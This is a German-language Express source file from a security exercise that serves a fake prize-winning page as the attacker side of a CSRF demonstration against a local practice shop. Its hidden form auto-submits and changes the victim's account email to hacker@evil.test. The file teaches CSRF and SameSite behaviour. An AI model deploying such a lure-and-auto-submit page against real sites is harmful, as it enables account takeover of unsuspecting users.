/**
 * Übung – Die "böse" Seite für den CSRF-Angriff:  npm run attacker
 *
 * Läuft auf http://127.0.0.1:4000 und greift http://localhost:3004 an.
 * "127.0.0.1" und "localhost" sind für SameSite VERSCHIEDENE Sites
 * (SameSite vergleicht Hosts, nicht Ports!) – deshalb im Browser unbedingt
 * über http://localhost:3004 anmelden.
 * (127.0.0.2 wäre aus dem Dev-Container heraus nicht per Port-Forwarding erreichbar.)
 */
import express from "express";

const app = express();

app.get("/", (_req, res) => {
  res.send(`<!doctype html>
<html lang="de">
<head><meta charset="utf-8"><title>Gewinnspiel!</title></head>
<body style="font-family: system-ui, sans-serif; text-align: center; padding: 4rem;">
  <h1>🎉 Herzlichen Glückwunsch – du hast ein Tablet gewonnen!</h1>
  <p>Einen Moment, wir leiten dich zur Gewinnabwicklung weiter …</p>

  <!-- Unsichtbares Formular, das sich selbst an den CampusShop schickt -->
  <form id="f" method="post" action="http://localhost:3004/konto/email">
    <input type="hidden" name="email" value="hacker@evil.test">
  </form>
  <script>setTimeout(() => document.getElementById("f").submit(), 1500);</script>
</body>
</html>`);
});

app.listen(4000, "127.0.0.1", () => {
  console.log("😈 Angreifer-Seite läuft auf http://127.0.0.1:4000");
});
